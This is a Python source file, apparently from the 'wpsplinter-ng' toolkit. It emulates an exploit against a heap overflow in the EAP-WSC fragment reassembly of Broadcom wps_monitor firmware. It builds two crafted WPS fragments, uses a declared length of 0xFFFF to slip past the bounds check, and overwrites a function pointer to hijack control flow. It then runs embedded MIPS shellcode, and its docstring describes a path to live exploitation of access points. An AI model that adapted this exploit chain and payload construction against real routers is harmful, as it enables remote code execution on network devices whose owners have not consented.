#!/usr/bin/env python3
"""
wpsplinter-ng Unicorn harness: verify the EAP-WSC reassembly overflow and
control-flow hijack against the REAL wps_monitor code of a firmware build,
using a profiler-generated profile (no hardcoded addresses).

Pipeline:
    profiler.py <fw.chk>              -> profile JSON (static analysis)
    emu_harness.py <profile.json>     -> emulated end-to-end exploit check
    WPSplinter.py -p <profile.json>   -> live exploitation (Broadcom AP)

The harness:
  1. maps the real PT_LOAD segments from the profile's binary
  2. auto-discovers the external-call slots (gp-relative GOT uses) inside
     the reassembly function and stubs them (memcpy / length-reader /
     message-processor / FRAG_ACK sender)
  3. feeds the two exploit fragments to the REAL reassembly function with
     declared_len = 0xFFFF (the bounds check compares only attacker data)
  4. verifies the overflow overwrote STA+rce_a0/rce_func/rce_tick,
     preserving whatever the profile's frag2_preserve list demands
  5. emulates the REAL indirect-call site -> jalr -> shellcode -> syscall

For authorized research on devices you own or are authorized to test.
"""
import argparse
import json
import struct
import sys

from unicorn import (
    UC_ARCH_MIPS,
    UC_HOOK_CODE,
    UC_HOOK_INTR,
    UC_HOOK_MEM_INVALID,
    UC_MODE_BIG_ENDIAN,
    UC_MODE_MIPS32,
    Uc,
)
from unicorn.mips_const import (
    UC_MIPS_REG_A0,
    UC_MIPS_REG_A1,
    UC_MIPS_REG_A2,
    UC_MIPS_REG_FP,
    UC_MIPS_REG_GP,
    UC_MIPS_REG_RA,
    UC_MIPS_REG_SP,
    UC_MIPS_REG_T9,
    UC_MIPS_REG_V0,
)

try:
    from profiler import (
        CTX_STA_SLOT_OFF,
        FRAG1_DATA,
        FRAG1_HDR,
        FRAG2_DATA,
        STRUCT_OFFSETS,
    )
except ImportError:
    sys.exit("[-] profiler.py must sit next to emu_harness.py")

MAGIC_BASE = 0x70000000       # stub page (mapped, jr $ra in every slot)
MAGIC_STOP = MAGIC_BASE + 0x20
STACK = 0x7F000000
STACK_SZ = 0x100000
SCRATCH = 0x60000000

WFA_VENDOR_ID = b"\x00\x37\x2A"
WFA_VENDOR_TYPE = struct.pack(">I", 1)
WSC_MSG = 0x04
WPS_FLAG_MF = 0x01
WPS_FLAG_LF = 0x02

MIPS_JR_RA = bytes([0x03, 0xE0, 0x00, 0x08]) + b"\x00\x00\x00\x00"
MIPS_SYSCALL = bytes([0x00, 0x00, 0x00, 0x0C])


def build_frag1_data(shellcode, buf):
    """Fragment 1 payload: shellcode at [2:], fake structs (exploit layout)."""
    payload = bytearray(FRAG1_DATA)
    payload[2:2 + len(shellcode)] = shellcode
    fake_level2 = (buf + FRAG1_HDR + 0x202) & 0xFFFFFFFF
    struct.pack_into(">I", payload, 0x112, fake_level2)
    struct.pack_into(">I", payload, 0x106, 0x00000000)
    struct.pack_into(">I", payload, 0x3CA, 0x00000005)
    return bytes(payload)


def build_frag2_data(sc_addr, fake_struct, sta, declared_len, total_len,
                     preserve):
    """Fragment 2 payload: overflow fields at FRAG1_DATA+34/38/42 plus the
    profile's frag2_preserve list (fields the reassembler re-reads)."""
    payload = bytearray(FRAG2_DATA)
    struct.pack_into(">I", payload, FRAG1_DATA + 34, fake_struct)
    struct.pack_into(">I", payload, FRAG1_DATA + 38, sc_addr)
    struct.pack_into(">I", payload, FRAG1_DATA + 42, sc_addr)
    control = {34, 38, 42}
    for off in (0, 4, 8, 10, 14, 18, 22, 26, 30):
        if off not in control:
            struct.pack_into(">I", payload, FRAG1_DATA + off, 0)
    values = {"declared_len": declared_len, "total_len": total_len,
              "sta_ptr": sta}
    for entry in preserve or []:
        val = values.get(entry["value"])
        if val is not None:
            struct.pack_into(">I", payload, entry["off"], val)
    return bytes(payload)


def build_eap_msg(identifier, opcode, flags, data, declared_len=None):
    """EAP-WSC fragment message as seen by the reassembler (14-byte header)."""
    wsc = WFA_VENDOR_ID + WFA_VENDOR_TYPE
    wsc += bytes([opcode, flags])
    if flags & WPS_FLAG_LF:
        wsc += struct.pack(">H", declared_len)
    wsc += data
    eap_len = 5 + len(wsc)
    msg = struct.pack(">BBH", 1, identifier, eap_len)
    msg += bytes([254]) + wsc
    return msg


def discover_external_calls(elf_data, segments, fn_addr, window=0x400):
    """
    Scan the reassembly function for gp-relative loads feeding jalr calls,
    tracing register flow backwards from each jalr. Returns list of dicts:
      {"slot": <gp+disp>, "table_k": <int|0>, "kind": "direct"|"table"}
    kind=direct:  lw $r, D($gp) ... jalr           -> slot holds the target
    kind=table:   lw $r, D($gp); addiu $r,K; jalr  -> target = *(slot) + K
    """
    import capstone
    md = capstone.Cs(capstone.CS_ARCH_MIPS, capstone.CS_MODE_MIPS32 +
                     capstone.CS_MODE_BIG_ENDIAN)
    md.detail = True
    MO = capstone.mips_const

    def v2o(v):
        for seg in segments:
            if seg["vaddr"] <= v < seg["vaddr"] + seg["filesz"]:
                return seg["file_off"] + (v - seg["vaddr"])
        return None

    off = v2o(fn_addr)
    if off is None:
        return []
    # bound the scan at the next function prologue (addiu $sp, $sp, -N)
    end = off + window
    for i in range(off + 16, min(off + window, len(elf_data) - 3), 4):
        w = struct.unpack(">I", elf_data[i:i + 4])[0]
        if (w >> 26) == 0x09 and ((w >> 21) & 0x1F) == 29 \
                and ((w >> 16) & 0x1F) == 29 and (w & 0x8000):
            end = i
            break
    code = elf_data[off:end]
    ins = list(md.disasm(code, fn_addr))

    def dst_reg(I):
        if I.operands and I.operands[0].type == MO.MIPS_OP_REG:
            return I.operands[0].reg
        return None

    calls = []
    seen = set()
    for i, I in enumerate(ins):
        if I.mnemonic != "jalr" or not I.operands:
            continue
        if I.operands[0].type != MO.MIPS_OP_REG:
            continue
        target = I.operands[0].reg
        slot_disp = None
        table_k = 0
        for j in range(i - 1, max(-1, i - 12), -1):
            L = ins[j]
            d = dst_reg(L)
            if d != target:
                continue
            if L.mnemonic == "lw" and len(L.operands) == 2:
                mem = L.operands[1]
                if (mem.type == MO.MIPS_OP_MEM and
                        mem.mem.base == MO.MIPS_REG_GP):
                    slot_disp = mem.mem.disp
                    break
                break  # non-gp lw clobbers target: not an external call
            if (L.mnemonic in ("addiu", "addi") and len(L.operands) == 3 and
                    L.operands[1].type == MO.MIPS_OP_REG):
                imm = L.operands[2].imm
                table_k = imm - 0x10000 if imm & 0x8000 else imm
                target = L.operands[1].reg
                continue
            if L.mnemonic == "move" and len(L.operands) == 2:
                target = L.operands[1].reg
                continue
            break  # any other def of target: stop tracing
        if slot_disp is None:
            continue
        kind = "table" if table_k else "direct"
        if slot_disp in seen:
            continue  # one table slot holds one pointer; first use wins
        seen.add(slot_disp)
        calls.append({"slot": slot_disp, "table_k": table_k, "kind": kind})
    return calls


class Harness:
    def __init__(self, profile):
        self.p = profile
        self.uc = Uc(UC_ARCH_MIPS, UC_MODE_MIPS32 | UC_MODE_BIG_ENDIAN)
        self.stop = False
        self.last_pc = 0
        self.reached_shellcode = False
        self.syscalls = []
        self._load_profile()

    def _load_profile(self):
        exp = self.p["exploit"]
        self.fw_path = exp["binary_path"]
        self.buf = exp["buffer_addr"]
        self.reassembly_fn = exp["reassembly_fn"]
        self.hijack_lw_site = exp["hijack_lw_site"]
        self.preserve = exp.get("frag2_preserve", [])
        self.binary = next(
            (b for b in self.p["binaries"]
             if b.get("static_analysis", {}).get("buffer_addr") == self.buf),
            None)
        if self.binary is None:
            sys.exit("[-] profile binary entry missing static analysis")
        sa = self.binary["static_analysis"]
        self.gp = sa["gp"]
        self.ctx_ptr_value = sa["ctx_ptr_value"]
        self.sta = sa["sta_base"]
        with open(self.fw_path, "rb") as f:
            self.elf_data = f.read()
        # segment table with file offsets via local ELF parse
        from profiler import ELF
        e = ELF(self.fw_path)
        self.segments = []
        for p_type, p_offset, p_vaddr, p_filesz, p_memsz in e.program_headers():
            if p_type == 1 and p_filesz:
                self.segments.append({"vaddr": p_vaddr, "filesz": p_filesz,
                                      "memsz": p_memsz, "file_off": p_offset})

    def _v2o(self, v):
        for seg in self.segments:
            if seg["vaddr"] <= v < seg["vaddr"] + seg["filesz"]:
                return seg["file_off"] + (v - seg["vaddr"])
        return None

    def map_all(self):
        uc = self.uc
        for seg in self.segments:
            start = seg["vaddr"] & ~0xFFF
            size = ((seg["vaddr"] + max(seg["filesz"], seg["memsz"])
                     - start) + 0xFFF) & ~0xFFF
            uc.mem_map(start, size)
            uc.mem_write(seg["vaddr"],
                         self.elf_data[seg["file_off"]:
                                       seg["file_off"] + seg["filesz"]])
        uc.mem_map(STACK, STACK_SZ)
        uc.mem_map(SCRATCH, 0x10000)
        uc.mem_map(MAGIC_BASE, 0x1000)
        for off in range(0, 0x40, 8):
            uc.mem_write(MAGIC_BASE + off, MIPS_JR_RA)

    def stub_got(self):
        uc = self.uc
        # session-open equivalent: *(P + ctx_sta_store_off) = STA
        store_off = (self.binary.get("static_analysis", {})
                     .get("ctx_sta_store_off")) or CTX_STA_SLOT_OFF
        uc.mem_write(self.ctx_ptr_value + store_off,
                     struct.pack(">I", self.sta))
        # discover + stub every external call in the reassembly function
        self.stubs = discover_external_calls(
            self.elf_data, self.segments, self.reassembly_fn)
        self.magic_for_slot = {}
        for i, call in enumerate(self.stubs):
            magic = MAGIC_BASE + 0x40 + i * 8
            self.uc.mem_write(magic, MIPS_JR_RA)
            slot_addr = (self.gp + call["slot"]) & 0xFFFFFFFF
            if call["kind"] == "direct":
                uc.mem_write(slot_addr, struct.pack(">I", magic))
            else:  # table: target = *(slot) + K  -> *(slot) = magic - K
                uc.mem_write(slot_addr,
                             struct.pack(">I", (magic - call["table_k"])
                                         & 0xFFFFFFFF))
            self.magic_for_slot[magic] = call
        print(f"[*] stubbed {len(self.stubs)} external call slot(s): "
              + ", ".join(f"gp{c['slot']:+#x}({c['kind']})"
                          for c in self.stubs))

    def hooks(self):
        def on_code(uc, address, size, user):
            self.last_pc = address
            call = self.magic_for_slot.get(address)
            if call is not None:
                self.handle_stub(uc, call)
            elif address == self.buf + 16 and not self.reached_shellcode:
                print(f"[***] PC reached shellcode at 0x{address:08x} "
                      f"- executing...")
                self.reached_shellcode = True

        def on_intr(uc, intno, user):
            v0 = uc.reg_read(UC_MIPS_REG_V0)
            a0 = uc.reg_read(UC_MIPS_REG_A0)
            names = {4005: "open", 4004: "write", 4006: "close",
                     4001: "exit"}
            desc = ""
            if v0 == 4005:
                raw = bytes(uc.mem_read(a0, 64))
                path = raw.split(b"\x00")[0].decode(errors="replace")
                desc = f'("{path}", flags=0x{uc.reg_read(UC_MIPS_REG_A1):x})'
            print(f"[***] SYSCALL from hijacked wps_monitor: "
                  f"{names.get(v0, v0)}{desc}")
            self.syscalls.append((v0, desc))
            self.stop = True
            uc.emu_stop()

        def on_mem_invalid(uc, access, address, size, value, user):
            print(f"[!] invalid mem access type={access} "
                  f"addr=0x{address:08x} size={size} @ PC "
                  f"0x{self.last_pc:08x}")
            return False

        self.uc.hook_add(UC_HOOK_CODE, on_code)
        self.uc.hook_add(UC_HOOK_INTR, on_intr)
        self.uc.hook_add(UC_HOOK_MEM_INVALID, on_mem_invalid)

    def _mapped(self, addr):
        ranges = [(s["vaddr"], s["vaddr"] + s["memsz"]) for s in self.segments]
        ranges += [(STACK, STACK + STACK_SZ), (SCRATCH, SCRATCH + 0x10000),
                   (MAGIC_BASE, MAGIC_BASE + 0x1000)]
        return any(lo <= addr < hi for lo, hi in ranges)

    def handle_stub(self, uc, call):
        a0, a1, a2 = (uc.reg_read(UC_MIPS_REG_A0),
                      uc.reg_read(UC_MIPS_REG_A1),
                      uc.reg_read(UC_MIPS_REG_A2))
        if call["kind"] == "table":
            # FRAG_ACK sender: ack-ok
            uc.reg_write(UC_MIPS_REG_V0, 0x1001)
            return
        # runtime classification of direct calls
        if 0 < a2 < 0x20000 and self._mapped(a0) and self._mapped(a1):
            uc.mem_write(a0, bytes(uc.mem_read(a1, a2)))   # memcpy
            uc.reg_write(UC_MIPS_REG_V0, a0)
            if self.sta <= a0 < self.sta + 0x2000:
                print(f"    [memcpy] dst=0x{a0:08x} len={a2} "
                      f"(buf offset {a0 - self.buf:+d})")
        elif self._mapped(a0) and a0 >= 0x10000:
            hi, lo = uc.mem_read(a0, 2)                    # length reader
            uc.reg_write(UC_MIPS_REG_V0, (hi << 8) | lo)
        else:
            uc.reg_write(UC_MIPS_REG_V0, 0x1012)           # msg processor

    def call_function(self, func, msg_addr):
        uc = self.uc
        sp = STACK + STACK_SZ - 0x1000
        uc.reg_write(UC_MIPS_REG_SP, sp)
        uc.reg_write(UC_MIPS_REG_FP, sp)
        uc.reg_write(UC_MIPS_REG_RA, MAGIC_STOP)
        uc.reg_write(UC_MIPS_REG_T9, func)
        uc.reg_write(UC_MIPS_REG_GP, self.gp)
        uc.reg_write(UC_MIPS_REG_A0, msg_addr)
        self.stop = False
        try:
            uc.emu_start(func, 0, count=200000)
        except Exception:
            if not self.stop:
                raise

    def run(self, shellcode):
        self.map_all()
        self.stub_got()
        self.hooks()

        sc_addr = (self.buf + 16) & 0xFFFFFFFF
        fake_struct = (self.buf + FRAG1_HDR + 0x102) & 0xFFFFFFFF
        print(f"[*] STA=0x{self.sta:08x} BUF=0x{self.buf:08x} "
              f"SC=0x{sc_addr:08x} fake=0x{fake_struct:08x}")

        frag1_total = FRAG1_HDR + FRAG1_DATA
        frag2_total = frag1_total + FRAG2_DATA
        self.uc.mem_write(self.sta + STRUCT_OFFSETS["declared_len"],
                          struct.pack(">I", 0xFFFF))

        frag1_data = build_frag1_data(shellcode, self.buf)
        frag2_data = build_frag2_data(
            sc_addr, fake_struct, self.sta, 0xFFFF, frag1_total,
            self.preserve)
        frag1_msg = build_eap_msg(1, WSC_MSG, WPS_FLAG_MF | WPS_FLAG_LF,
                                  frag1_data, declared_len=0xFFFF)
        frag2_msg = build_eap_msg(2, WSC_MSG, 0, frag2_data)

        msg1 = SCRATCH + 0x2000
        msg2 = SCRATCH + 0x4000
        self.uc.mem_write(msg1, frag1_msg)
        self.uc.mem_write(msg2, frag2_msg)

        print(f"[*] frag1: {len(frag1_msg)}B msg, eap_len="
              f"{struct.unpack('>H', frag1_msg[2:4])[0]}")
        self.call_function(self.reassembly_fn, msg1)
        total = struct.unpack(
            ">I", self.uc.mem_read(self.sta + STRUCT_OFFSETS["total_len"],
                                   4))[0]
        print(f"[*] after frag1: total_len={total} (expect {frag1_total})")

        print(f"[*] frag2: {len(frag2_msg)}B msg, eap_len="
              f"{struct.unpack('>H', frag2_msg[2:4])[0]}")
        self.call_function(self.reassembly_fn, msg2)
        total = struct.unpack(
            ">I", self.uc.mem_read(self.sta + STRUCT_OFFSETS["total_len"],
                                   4))[0]
        print(f"[*] after frag2: total_len={total} (expect {frag2_total})")

        a0v = struct.unpack(
            ">I", self.uc.mem_read(self.sta + STRUCT_OFFSETS["rce_a0"], 4))[0]
        fptr = struct.unpack(
            ">I",
            self.uc.mem_read(self.sta + STRUCT_OFFSETS["rce_func"], 4))[0]
        tick = struct.unpack(
            ">I",
            self.uc.mem_read(self.sta + STRUCT_OFFSETS["rce_tick"], 4))[0]
        print(f"[*] STA+0x1044 ($a0 src)   = 0x{a0v:08x} "
              f"(expect 0x{fake_struct:08x})")
        print(f"[*] STA+0x1048 (func ptr)  = 0x{fptr:08x} "
              f"(expect 0x{sc_addr:08x})")
        print(f"[*] STA+0x104c (tick ptr)  = 0x{tick:08x} "
              f"(expect 0x{sc_addr:08x})")

        if not (fptr == sc_addr and tick == sc_addr
                and a0v == fake_struct):
            print("[-] overflow fields not as expected")
            return False

        # emulate the REAL indirect-call site (profile-derived)
        sp = STACK + STACK_SZ - 0x2000
        self.uc.reg_write(UC_MIPS_REG_SP, sp)
        self.uc.reg_write(UC_MIPS_REG_FP, sp)
        self.uc.reg_write(UC_MIPS_REG_RA, MAGIC_STOP)
        self.uc.reg_write(UC_MIPS_REG_GP, self.gp)
        self.uc.reg_write(UC_MIPS_REG_T9, self.hijack_lw_site)
        self.uc.reg_write(UC_MIPS_REG_V0, self.sta)  # $2 = STA for the lw
        self.stop = False
        print(f"[*] emulating real call site 0x{self.hijack_lw_site:08x} "
              f"(lw STA+rce_func; jalr)...")
        try:
            self.uc.emu_start(self.hijack_lw_site, 0, count=10000)
        except Exception:
            pass
        return self.reached_shellcode and bool(self.syscalls)


def make_shellcode():
    # open("/tmp/wpspwn", O_WRONLY|O_CREAT|O_TRUNC); INTR hook stops on it
    return bytes.fromhex(
        "27bdffc0"
        "3c082f74" "35086d70" "afa80000"
        "3c082f77" "35087073" "afa80004"
        "3c087077" "35086e00" "afa80008"
        "03a02025"
        "3c050000" "34a50301"
        "3c060000" "34c601a4"
        "3c020000" "34420fa5"
        "0000000c"
    ) + b"\x00" * 16


def main():
    ap = argparse.ArgumentParser(
        description="wpsplinter-ng emu harness: profile -> emulated exploit")
    ap.add_argument("profile", help="profile JSON from profiler.py")
    args = ap.parse_args()
    with open(args.profile) as f:
        profile = json.load(f)
    if not profile["exploit"].get("buffer_addr"):
        sys.exit("[-] profile has no verified buffer_addr "
                 "(run profiler.py / oracle first)")

    h = Harness(profile)
    ok = h.run(make_shellcode())
    print()
    if ok:
        exp = profile["exploit"]
        print("=" * 64)
        print("[+] EXPLOIT CHAIN EXECUTED UNDER EMULATION")
        print(f"    binary : {exp['binary_path']}")
        print(f"    buffer : 0x{exp['buffer_addr']:08x} "
              f"(STA 0x{exp['sta_base']:08x})")
        print("    bounds check bypassed via declared_len=0xFFFF")
        print("    rce_func ptr overwritten -> jalr -> shellcode -> syscall")
        print("=" * 64)
        return 0
    print("[-] harness did not reach shellcode")
    return 1


if __name__ == "__main__":
    sys.exit(main())
